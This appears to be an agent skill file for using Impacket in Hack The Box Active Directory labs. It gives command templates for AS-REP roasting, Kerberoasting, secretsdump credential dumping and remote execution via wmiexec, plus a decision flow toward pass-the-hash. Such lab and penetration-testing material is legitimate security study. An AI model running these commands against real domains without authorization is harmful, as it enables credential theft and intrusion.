---
name: Impacket
description: Impacket workflows for Kerberos/SMB/credentialed execution in HTB AD environments.
metadata:
  category: tool
---

# Impacket

## Key tools
- `GetNPUsers.py` - AS-REP roasting
- `GetUserSPNs.py` - Kerberoasting
- `secretsdump.py` - dump secrets (authorized)
- `psexec.py`/`wmiexec.py`/`smbexec.py` - remote exec (when creds/admin)
- `smbserver.py` - host files

## Examples
```bash
GetNPUsers.py <domain>/ -dc-ip <dc-ip> -usersfile users.txt -no-pass
GetUserSPNs.py <domain>/<user>:<pass> -dc-ip <dc-ip> -request
wmiexec.py <domain>/<user>:<pass>@<target>
secretsdump.py <domain>/<user>:<pass>@<dc-ip>
```

## Decision triggers
- Valid domain creds -> try SPN roast, shares, remote exec.
- Hashes obtained -> pass-the-hash where appropriate.
- Local admin on DC/host -> secretsdump for proof (HTB scope only).

## Output
Tickets/hashes, command execution evidence, dumped credential material paths.
